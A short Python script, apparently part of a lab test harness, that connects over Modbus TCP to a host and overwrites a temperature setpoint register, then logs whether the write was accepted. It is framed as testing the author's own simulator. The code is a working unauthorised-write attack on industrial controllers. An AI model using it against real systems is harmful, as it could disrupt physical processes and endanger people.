"""Lab-only attacker (our own container against our own simulator). Reads the setpoint, writes a new one,
reads it back. Usage: python attacker.py <host> <setpoint C>"""
import sys
from pymodbus.client import ModbusTcpClient
from common import dec, enc, log, SETPOINT_REG

host, target = sys.argv[1], float(sys.argv[2])
c = ModbusTcpClient(host, port=502, timeout=3)
if not c.connect():
    log(src="attacker", target=host, result="CONNECT_FAILED"); sys.exit(0)
before = c.read_holding_registers(SETPOINT_REG, count=1, slave=1)
w = c.write_register(SETPOINT_REG, enc(target), slave=1)
after = c.read_holding_registers(SETPOINT_REG, count=1, slave=1)
log(src="attacker", target=host, before=dec(before.registers[0]) if not before.isError() else str(before),
    requested=target, write_result="exception %s" % getattr(w, "exception_code", "") if w.isError() else "accepted",
    after=dec(after.registers[0]) if not after.isError() else str(after))
